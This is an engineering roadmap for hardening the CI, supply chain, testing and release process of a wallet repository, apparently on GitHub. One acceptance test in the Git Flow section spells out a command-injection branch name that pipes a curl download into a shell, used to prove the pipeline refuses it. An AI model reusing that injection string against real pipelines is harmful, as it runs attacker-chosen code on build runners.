# Technical foundation

The machinery that makes quality **enforced by the build and the platform, not by memory**.
Each item names the choice, why it is the strongest one available for this repository, what
was rejected, and the observable check that proves it is in place.

The bar is deliberately high: a wallet core where one unreviewed line can move money is the
place for the strictest settings a tool offers, not its defaults. Where the strict choice has
a real cost, the cost is written next to it.

State on 2026-11-19, `develop` at `d99623d`: no `.github/`, no CI, no coverage tool, no static
analysis beyond the architecture tests, no dependency scan. Already in place and kept:
`HexagonalArchitectureTest`, `ModuleBoundariesTest`, `TestPyramidTest`,
`MigrationNamingConventionTest`, `ConfigurationHygieneTest`, self-redacting `Pin` /
`PhoneNumber` / `OtpCode`, secrets without fallback.

Added since, on `feature/api-contract-tests`: a fourth test level, **contract**, on the
payment journey — 57 tests, no database — with the published
`api-contract/payments.openapi.json` held to them (§14), and MapStruct at both edges, with
unmapped fields failing the build.

Coverage baseline measured on 2026-11-13 at `f7cf39d` (JaCoCo through a temporary init script):
all suites **91.9 % lines / 83.9 % branches**; unit suite alone 52.9 / 62.6, with `domain` at
93.1 / 83.4 and `auth/application` at **30.0 / 0**.

Since `feature/jacoco-coverage`, coverage is a gate of `check` (§6), measured without
`KoraCoreApplication` and the generated `*MapperImpl`. At `e150bdd` it stood at **92.3 % lines
/ 84.5 % branches** for all suites, with `auth/application` at **30.0 / 0** in the unit suite.
The unit tests written on that branch brought the hexagon to **99.9 / 99.3** and payment to
**100 / 100**, and turned up two expiry bugs, fixed there. All suites: **96.9 / 94.3**.

---

## Principles

1. **Fail, never warn.** A check that only warns is ignored by the second week. Every gate
   below blocks the merge.
2. **Ratchet, never a fixed number.** Thresholds start at the measured value and can only go
   up. A global percentage hides where the risk is.
3. **Prove it red first.** Each gate is shown failing on a throwaway pull request before it
   is declared in place.
4. **Pin everything that executes.** Actions by commit SHA, the Gradle wrapper by checksum,
   dependencies by lock file and verification metadata, Node by version file.
5. **Least privilege by default.** Every workflow starts with read-only permissions and
   widens only per job.
6. **The hexagon stays clean.** `application/` and `ports/` keep an empty framework
   allow-list: instrumentation, flags and tracing live in adapters and `config/`.
7. **The API and the app never block each other.** Two pipelines, two release lines, one
   contract checked by machine.
8. **Decisions with a rejected alternative get an ADR** (ADR-010 onward).

---

## P0 — Foundations

Nothing else is enforceable without these. Order matters: the required checks must exist
before branch protection makes them required, or every merge blocks on a check that never
reports.

### 1. Git Flow guardrails

- [x] `.github/workflows/git-flow.yml`, triggered by `pull_request` only — **never**
      `pull_request_target`, which runs fork code with a write token.
- [x] Top-level `permissions: {}`; each job asks only for `contents: read`.
- [x] Branch-name check: `^(feature|hotfix)/[a-z0-9-]+$` and
      `^release/(api|mobile)-v[0-9]+\.[0-9]+$`, plus the right base: `feature/*` into
      `develop` only; `hotfix/*` and `release/*` into `main` and `develop`. Also `fix/*` into
      `develop`, as `CONTRIBUTING.md` §3 has it (ADR-011).
- [x] Commit lint over `git log --no-merges <base>..<head>` — **by range, never by date**,
      so a back-dated commit is still judged and the retired `[#module] feature:` history is
      never re-judged. Conventional Commits subject
      `^(feat|fix|refactor|test|docs|perf|chore|revert)(\([a-z-]+\))?!?: .+`.
- [x] Written in POSIX shell, no Node or commitlint dependency: nothing to scan, nothing to
      update, runnable locally.
- [x] Untrusted input (branch name, PR title) reaches scripts only through `env:`, quoted —
      never interpolated as `${{ … }}` inside `run:` (script injection).
- [x] `.github/pull_request_template.md`: summary, evidence, checklist, and a warning that the
      repository is public — synthetic data only, no `.env` value, token, OTP or real phone
      number.
- [x] **zizmor** (static analyser for GitHub Actions) runs on every change to `.github/`, at
      its strictest persona, and fails on any finding.
- [x] A required check that fails when `.github/**` changes without the label
      `guardrail-change`: a PR cannot quietly weaken the rules it is judged by. CODEOWNERS
      review was rejected — with a single maintainer, GitHub refuses self-approval and every
      such PR would deadlock.
- [ ] **Configuration lint out of JUnit.** `ConfigurationHygieneTest` reads repository
      files, not application code: it is a lint that runs in the test suite only because no
      CI existed. Its four rules move to one script, `scripts/lint-config.sh`, called by a
      required CI job **and** by a pre-commit hook — the hook for early feedback, the CI job
      as the gate, since a hook can be skipped:
      - no secret declares a fallback in `application*.yaml` (`${VAR:default}`);
      - no credential is hard-coded in the Compose files or the configuration;
      - every `${VAR}` referenced is listed in `.env.example`;
      - every example password or secret is exactly the command that generates it, in angle
        brackets — `<openssl rand -hex 16>`, `<openssl rand -base64 48>` — and nothing else.
      Then `ConfigurationHygieneTest` is deleted, with the `inputs.files(...)` block of
      `build.gradle` that only exists so Gradle reruns it when those files change. **Only once
      the CI job is required**: removing the test before would leave no gate at all.

*Done when* throwaway PRs with a bad branch name, a wrong base, a commit without a type, and
an injected branch name (`feature/a";curl${IFS}x|sh;#`) are each refused, and nothing runs.
A throwaway PR that sets `POSTGRES_PASSWORD=postgres` in `.env.example`, or a secret fallback in
`application.yaml`, is refused by the configuration lint.

### 2. API pipeline — `.github/workflows/api-ci.yml`

- [x] Triggers: every PR, every push to `develop` and `main`.
- [x] **Path filter inside the job**, not in `on.paths`: a required check filtered at the
      trigger never reports on a PR that touches only `mobile/**` and blocks it forever as
      "Expected". The job runs, sees no API change, and reports success in seconds.
- [x] Wrapper validation first: a tampered `gradle-wrapper.jar` would run arbitrary code on
      the runner. Done by `setup-gradle` itself, whose `validate-wrappers` is on by default.
- [x] `actions/setup-java` with Temurin 21 (see item 15 for 25), `gradle/actions/setup-gradle`
      with the cache read-only on PRs and read-write on `develop`.
- [x] Gradle **configuration cache** and **build cache** on, `--no-daemon` off (the action
      manages it), `org.gradle.caching=true` in `gradle.properties`.
- [ ] Unit, integration and e2e as **separate tasks and separate check runs** (item 5), unit
      first: a red unit test answers in about 30 s instead of 2 min 44 s.
- [x] Testcontainers on the GitHub-hosted Ubuntu runner (Docker is present); container reuse
      off in CI; one PostgreSQL per JVM through `KoraPostgres`, as today.
- [ ] JUnit XML published as check annotations, so a failure points at the line in the PR.
- [x] **No test retry.** A flaky test is a defect with a backlog item, never re-run until
      green: in a ledger, flakiness is usually a race.
- [x] Every third-party action pinned by full commit SHA, with the version in a comment.
- [x] `step-security/harden-runner` with `egress-policy: block` and an allow-list per job: a compromised
      dependency cannot exfiltrate from the runner. The deploy job alone stays in audit (`deployment.md` §10).
- [x] `concurrency` group per ref, `cancel-in-progress` on PRs only.

*Done when* a red test, a red architecture test and a tampered wrapper each block the merge,
and a `mobile/**`-only PR shows this check green, not pending.

### 3. Mobile pipeline — `.github/workflows/mobile-ci.yml`

- [ ] Same trigger and in-job path filter rule, on `mobile/**`.
- [ ] Node pinned by `mobile/.nvmrc` (does not exist today), read by `actions/setup-node`;
      `engines` in `package.json` matching it, with `engine-strict`.
- [ ] `npm ci` (lock file only), then `npm run typecheck`, `npm run lint` (already
      `--max-warnings=0`), `npm run format:check` (exists but is not in `verify` today),
      `npm test -- --coverage`, `npm run audit`.
- [ ] `npm audit signatures`: verifies registry signatures and provenance of every installed
      package.
- [ ] Jest `coverageThreshold` set to the measured baseline, then ratcheted like the API.

*Done when* the API and the app each merge while the other's pipeline is red.

### 4. Platform versions

- [x] **Spring Boot 4.0.3 → 4.0.8**: closes the jackson-databind 2.20.2 CVEs (8.1); the
      dependency scan of item 7 fails without it.
      Done 2026-12-06 with **4.0.10**: the first Trivy scan of the image found 49 HIGH and
      CRITICAL vulnerabilities, all in dependencies 4.0.3 manages — Tomcat, Spring Framework and
      Security, Spring Data, Jackson 2 and 3, Micrometer, pgjdbc. 4.0.10 brings a fixed version of
      each.
- [x] **Testcontainers 1.20.4 → the version the Boot BOM manages** (2.0.3 in the 4.0.1 BOM):
      `build.gradle` pins 1.20.4 by hand, against the BOM. Testcontainers 2 renamed its
      modules (`testcontainers-postgresql`, `testcontainers-junit-jupiter`); drop the explicit
      versions and let the BOM decide. Done 2026-12-05: the core already resolved to 2.0.3 under
      the 1.20.4 modules, an unsupported mix; every module is 2.0.3 now, and
      `org.testcontainers.postgresql.PostgreSQLContainer` replaces the deprecated class.
- [ ] Gradle **version catalog** (`gradle/libs.versions.toml`): one place for every version.

### 5. Branch protection — GitHub rulesets, applied last in P0

- [ ] Rulesets (not classic protection) on `develop` and `main`: pull request required,
      required checks from items 1–3 (and 7–8 once they exist), conversations resolved,
      **merge commits only** (squash and rebase off at repository level), no force-push, no
      deletion, **signed commits required**.
- [ ] **Bypass list empty**, rules enforced on administrators. Break-glass is a PR that edits
      the ruleset, carrying the `guardrail-change` label.
- [ ] 0 required approvals: with one maintainer, GitHub refuses self-approval. Independent
      review is recorded on the PR, not faked with a second account.
- [ ] Tags `api/v*` and `mobile/v*` protected from deletion and moves.
- [x] The applied ruleset exported as JSON under `.github/rulesets/` and updated in the same
      PR as any settings change, so drift shows in history.
- [ ] **Require branches to be up to date before merging.** The repository is user-owned,
      and GitHub offers the merge queue to organisation-owned repositories only. Without a
      queue, this rule is what guarantees that the checks ran against the exact result of
      the merge, not against a stale base. Recorded gap: no batching of concurrent PRs —
      acceptable with one maintainer; revisit if the repository moves to an organisation.

*Done when* a direct push, a force-push and a deletion on `develop` and `main` are refused for
the admin too, and an unsigned commit cannot merge.

---

## P1 — Measured quality

### 6. Coverage — JaCoCo, four instruments

- [x] A `unitTest` task beside `test`, filtered on `*.unit.*`, the level `TestPyramidTest`
      asserts. `test` stays every level; the unit level runs a second time, alone, for its own
      measure (about 15 s, no Docker). `integrationTest` and `e2eTest` are not split out: no
      gate reads them on their own yet. `gradle/coverage.gradle`.
- [x] **Ratchet** — all suites, globally and per module: floors in
      `config/coverage-floors.properties`, at the measure (96.9 % lines / 94.3 % branches
      globally). `verifyCoverage`, a dependency of `check`, fails below a floor and prints
      every measure above its floor, so raising one is a one-line diff. Proven red by a floor
      set 0.1 above its measure.
- [x] **Pyramid gate** — the hexagon, `<module>/domain` and `<module>/application`, measured
      on `unitTest` alone, with fixed minimums: **100 / 100 for payment**, the code that moves
      money; **90 / 90** for every other module and for the hexagon as a whole. Written test
      first, the code stays near 100; 90 is the floor that breaks the build. Coverage that
      only e2e provides is not coverage of the domain.
- [ ] **Critical paths at 100 % branches** — a named list in the build (`Ledger`,
      `Transaction`, the `*State` classes, `RetryPolicy`, the use cases that call the
      provider). A class enters when its gaps are closed; leaving needs a justification in
      the same diff, as `FRAMEWORK_ALLOW_LIST` does.
- [x] Exclusions: `KoraCoreApplication` and the classes MapStruct generates (`*MapperImpl`),
      whose null checks are not ours and halved the adapters' branch figure. `config/` and
      the handwritten `adapters/` are measured.
- [ ] XML reports for Sonar — **read by SonarQube Cloud** (`gradle/sonar.gradle`); HTML as a CI
      artifact — not yet: a failed run keeps the test reports, not the coverage.

### 7. Close the gaps the measure revealed

- [ ] Unit tests with the in-memory doubles for `RegisterService`, `LoginService`,
      `VerifyOtpService` (`auth/application` at 30 % in the unit suite).
- [ ] `ReversePaymentService` failure paths: 21 lines and 6 branches covered by no suite.
- [ ] `RetryPolicy` branches; `AccountBlockedException`, `DuplicateEmailException`,
      `MailDeliveryException` thrown in `src/main` and reached by no test.

### 8. Compile-time correctness — Error Prone + NullAway

- [ ] **Error Prone** on every compile, warnings as errors, with a curated list of extra
      checks enabled. Catches at compile time what Sonar finds after the fact.
- [ ] **NullAway** in JSpecify mode: null-safety checked by the compiler. Spring Framework 7
      is annotated with JSpecify, so the boundary with the framework is checked too.
- [ ] Cost, decided in an ADR: `@NullMarked` lives in `package-info.java`, and
      `org.jspecify` would be the **first entry of `FRAMEWORK_ALLOW_LIST`** for `domain`,
      `application` and `ports`. JSpecify is annotations only, with no runtime dependency; the
      justification is exactly that line.
- [ ] **Spotless** with palantir-java-format, checked in CI, applied locally: formatting is
      never a review comment.

### 9. Supply chain

- [ ] **Gradle dependency locking** (`lockAllConfigurations()`) and **dependency
      verification** (`gradle/verification-metadata.xml`, SHA-256 and signatures): a
      re-published artifact under the same version fails the build.
- [ ] **OSV-Scanner** on `gradle.lockfile` and `mobile/package-lock.json`, failing on any
      known vulnerability of CVSS ≥ 7 not listed with a dated reason in an ignore file.
      Preferred to OWASP dependency-check: faster, no NVD API key, one tool for both stacks.
- [ ] `actions/dependency-review-action` on PRs: blocks a PR that *adds* a vulnerable or
      licence-incompatible dependency.
- [ ] `gradle/actions/dependency-submission` on `develop`: the Gradle graph reaches GitHub's
      dependency graph and its alerts.
- [ ] **Renovate** rather than Dependabot: grouped updates, lock-file maintenance, Gradle
      version catalogs and GitHub Actions digests in one place, a dependency dashboard.
      Branch names configured to pass the branch check (`feature/renovate-<topic>`). Needs the
      Renovate GitHub app — a maintainer action.
- [ ] **Secret scanning with push protection** in the repository settings (free for public
      repositories), plus **gitleaks** in CI for the history and for what push protection
      does not know.
- [ ] **CycloneDX SBOM** for the API (Gradle plugin) and the app (`@cyclonedx/cyclonedx-npm`),
      built on every `develop` push and attached to releases.

### 10. Static analysis — CodeQL and SonarQube Cloud

- [ ] **CodeQL** (free for public repositories) for Java and JavaScript/TypeScript, with the
      `security-extended` query suite, on PRs and weekly. Results gate the merge on new
      high or critical alerts.
- [ ] **SonarQube Cloud** (free for public repositories). A maintainer creates the
      organisation and the token, stored as the `SONAR_TOKEN` secret. The scanner side and
      `api-ci.yml` are in place (ADR-010); the OSS plan, MIT licence, brings custom gates and
      pull request analysis on `develop`. Steps: `docs/development/ci.md` §2.
- [ ] Two Sonar projects, one per product — the API's key is `Geekers-Joel237_kora-core` — each reading its own coverage (JaCoCo XML, Jest
      lcov).
- [ ] Quality gate on new code: coverage ≥ 90 %, 0 bugs, 0 vulnerabilities, 0 unreviewed
      hotspots, duplication < 3 %, maintainability A, cognitive complexity ≤ 15 per method.
      Required check.

### 11. OpenSSF Scorecard

- [ ] `ossf/scorecard-action` weekly and on `main`: an external measure of the repository's
      security posture (pinned actions, token permissions, branch protection, signed
      releases). The score is a ratchet like coverage.

---

## P2 — Production grade

### 12. Mutation testing — PIT

- [ ] `pitest` with the JUnit 5 plugin on `*/domain/**`, **incremental history** so a PR only
      re-mutates what changed.
- [ ] First run records the baseline score; the threshold is that score, ratcheted. Coverage
      proves the lines ran; mutation proves the assertions would notice a change.
- [ ] Runs on PRs that touch `domain/`; full run nightly.

### 13. Observability — OpenTelemetry

- [ ] `spring-boot-starter-opentelemetry` (managed by the Boot 4 BOM): Micrometer
      Observation bridged to OpenTelemetry, OTLP export of traces, metrics and logs — **in
      every profile**, not only `perf` (closes state of view L-15).
- [ ] Observations in **adapters only**: the REST edge, the `TransactionBoundary`
      implementation, the provider adapter, JDBC. TX-1, provider I/O and TX-2 come out as
      distinct spans **without** a single Micrometer import in `application/`.
- [ ] Trace id linked to the existing correlation id; incoming `traceparent` honoured; the
      app sends `traceparent` on every call.
- [ ] RED metrics on every endpoint and provider operation; business metrics: operations by
      outcome, `UNKNOWN` count, active holds and their age, retries, retry exhaustion.
      Exemplars link a latency bucket to a trace.
- [ ] **Cardinality guard**: a test fails if a meter carries a customer id, a phone number or
      an amount as a label.
- [ ] Structured JSON logs (Boot's native structured logging), with `trace_id` and `span_id`.
- [ ] Local stack as a compose profile: OpenTelemetry Collector + Grafana LGTM. First alert
      rules (stuck `INITIALIZED` / `AUTHORIZED`, provider error rate, retry exhaustion), each
      with a runbook entry. Rules versioned in the repository.

### 14. API contract — machine-checked

A layer of the Definition of Done in its own right: a change to a status, a content type
or a body field of the API is a reviewed diff, or the build fails.

- [x] **Contract tests on the payment journey** — cash-in, cash-out, transfer, balance,
      history. The real web layer, security filter chain and exception handlers; the use
      cases replaced by programmable doubles; tokens from the real issuer. Each case
      compared, status, content type and body, to a committed file under
      `src/test/resources/contracts/`; a difference writes `*.received.json` and fails.
      `TestPyramidTest` knows the level and forbids a database or a server on it.
- [x] **The published spec is committed**, `api-contract/payments.openapi.json`, and compared
      to `/v3/api-docs` on every build. Its declared responses must **equal** the ones the
      contract tests observe — an undeclared status and an untested declared one both fail.
- [ ] **The operator reversal, end to end**: `POST /admin/payments/{txId}/reverse` under
      contract and in the published spec, and its correlation id taken from the
      `X-Correlation-Id` header it declares rather than from the body. Deliberately left for
      later, as one piece.
- [ ] Contract tests for `/auth/**`: `auth` is exempt from the contract level today, by
      decision, in `TestPyramidTest`.
- [ ] The spec published for the whole API, not only the payment journey.
- [ ] **oasdiff** in the API pipeline: a breaking change (removed field, narrowed type, new
      required parameter, changed status) fails unless the PR carries the label
      `breaking-change` and a versioned rollout.
- [ ] The app's API types are **generated** from the committed spec (`openapi-typescript`):
      contract drift becomes a TypeScript compile error in the mobile pipeline.

### 15. Java 25 LTS and virtual threads — decided by measurement

- [ ] Java 25 is the current LTS. JEP 491 (Java 24) stopped `synchronized` from pinning
      virtual threads, which removes the main reason not to use them.
- [ ] The payment path blocks about 1.4 s on the provider while holding no connection
      (ADR-004). Virtual threads (`spring.threads.virtual.enabled=true`) let Tomcat hold
      thousands of such waits without a large platform-thread pool.
- [ ] Adopt only with a k6 run against the ADR-005 gates, before and after, recorded in an
      ADR. The HikariCP pool size still bounds concurrent transactions; virtual threads move
      the limit, they do not remove it.

### 16. Feature flags

- [ ] A `FeatureFlags` port in the kernel; static per-profile configuration
      `kora.features.*`; one inventory (name, type, owner, creation date, removing change)
      validated at boot — an unknown or ill-typed flag stops the application.
- [ ] Read only in `config/` (wiring the old or the new use case) or `adapters/in` (an
      endpoint off answers 404). Never on a financial invariant, a security control or the
      audit trail. OpenFeature can sit behind the same port later, when runtime switching is
      needed.

### 17. Acceptance suite — black-box BDD

- [ ] Cucumber-JVM on the JUnit Platform suite engine, in an `acceptanceTest` task, against
      the **packaged jar** started in CI with a Testcontainers PostgreSQL — the artefact that
      ships, not a test context.
- [ ] Assertions only on what a customer, an operator or an auditor can observe: HTTP
      responses, balances, history. `TestPyramidTest` taught the new level.
- [ ] `@money` and `@security` scenario sets run on every PR as a regression net.

### 18. Database migrations

- [ ] **squawk** lints every new migration for PostgreSQL operations that take dangerous
      locks (`ADD COLUMN … DEFAULT` on large tables, `CREATE INDEX` without `CONCURRENTLY`,
      `NOT NULL` without a validated `CHECK`). Backs the expand / contract rule.
- [ ] A CI job applies every migration to a database built from the **previous release's**
      schema, then runs `flyway validate`: a migration that only works on an empty database
      fails here.

### 19. Performance guard

- [ ] Nightly workflow running the k6 smoke of `perf/` against the ADR-005 SLO gates,
      thresholds as failures; trend kept as an artefact. A regression is found the next
      morning, not at the next load test.

### 20. Releases — one line per product

- [ ] **git-cliff** computes the next version and the changelog from Conventional Commits,
      scoped by path (`--include-path` for the API, `mobile/**` for the app). Works with Git
      Flow release branches, unlike tools that assume trunk-based release PRs.
- [ ] Signed tags `api/vX.Y.Z` and `mobile/vX.Y.Z`; GitHub release with the artefact, its
      SBOM, and **build provenance attestations** (`actions/attest-build-provenance`, SLSA
      Build Level 2+), verifiable with `gh attestation verify`.
- [ ] Release checklist: rollback written and tried (previous jar on the new schema), flags
      able to switch new behaviour off.

---

## Later, with roadmap Step 9 (containers)

- [x] Image built with Jib or buildpacks onto a distroless, non-root base; read-only root file
      system. Built with a multi-stage `Dockerfile` instead, layered, on distroless Java 21
      (Debian 13) as `nonroot`, with a read-only root and no capability (ADR-012).
- [x] Trivy image scan as a required check; cosign signature and SBOM attestation on the image.
      Trivy runs on every pull request and every release; the provenance is attested through
      Sigstore by `actions/attest-build-provenance`, the SBOM attached by Buildx (ADR-013).

---

## Order

```
1 → 2 → 3 → 4 → 5        foundations; protection last, once its checks report
6 ∥ 7, then 8 → 9 → 10 → 11
12 → 13 → 14 → 15 → 16 → 17 → 18 → 19 → 20
```

## Decisions to record as ADRs

| Decision | Rejected alternative |
|---|---|
| Commit lint in shell, by range | commitlint (Node dependency); date-based exemption (back-dating) |
| `guardrail-change` label check | CODEOWNERS review (self-approval deadlock) |
| Rulesets with an empty bypass list, 0 approvals | admin bypass; a second account to fake approval |
| Coverage ratchet + pyramid gate + critical list | one global percentage |
| `org.jspecify` as the first `FRAMEWORK_ALLOW_LIST` entry | no compile-time null-safety |
| OSV-Scanner + dependency-review | OWASP dependency-check |
| Renovate | Dependabot |
| Committed OpenAPI spec, oasdiff, generated client types | hand-maintained contract document only |
| Java 25 + virtual threads, if the k6 run says so | stay on 21 |
| git-cliff with per-product tags | release-please (trunk-based release PRs) |

## Maintainer actions outside the code

- [ ] Create the SonarQube Cloud organisation; store `SONAR_TOKEN`.
- [ ] Install the Renovate GitHub app.
- [ ] Enable secret scanning with push protection, and private vulnerability reporting.
- [ ] Set up SSH commit signing locally (required by the ruleset).
- [ ] Set the repository default workflow token to read-only; require approval for workflows
      from outside contributors.
